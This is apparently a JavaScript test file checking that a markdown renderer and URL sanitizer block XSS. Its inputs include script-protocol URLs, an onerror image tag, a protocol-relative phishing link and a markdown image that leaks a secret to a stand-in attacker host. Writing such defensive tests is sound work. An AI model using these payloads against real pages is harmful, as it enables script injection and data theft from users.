import test from 'node:test';
import assert from 'node:assert/strict';
import { renderMarkdownSafe, sanitizeUrl } from '../src/utils/markdown.ts';

test('sanitizeUrl blocks XSS protocols and protocol-relative URLs', () => {
  assert.equal(sanitizeUrl('javascript:alert(1)'), null);
  assert.equal(sanitizeUrl('java\nscript:alert(1)'), null);
  assert.equal(sanitizeUrl('vbscript:msgbox(1)'), null);
  assert.equal(sanitizeUrl('data:text/html,<script>alert(1)</script>'), null);
  assert.equal(sanitizeUrl('//evil.example.com/phish'), null);

  assert.equal(sanitizeUrl('https://example.com/docs'), 'https://example.com/docs');
  assert.equal(sanitizeUrl('mailto:team@example.com'), 'mailto:team@example.com');
  assert.equal(sanitizeUrl('/uploads/20261221/demo.png'), '/uploads/20261221/demo.png');
});

test('renderMarkdownSafe escapes raw HTML and downgrades external markdown images to links', () => {
  const xssHtml = renderMarkdownSafe('<img src=x onerror=alert(1)><script>evil()</script>');
  assert.ok(!xssHtml.includes('<script>'));
  assert.ok(!xssHtml.includes('<img src=x'));
  assert.ok(xssHtml.includes('&lt;script&gt;'));

  const exfil = renderMarkdownSafe('![leak](https://attacker.example/pixel?secret=123)');
  assert.ok(!exfil.includes('<img '));
  assert.ok(exfil.includes('[外部图片:'));

  const localImg = renderMarkdownSafe('![ok](/uploads/20261221/a.png)');
  assert.ok(localImg.includes('<img src="/uploads/20261221/a.png"'));
});
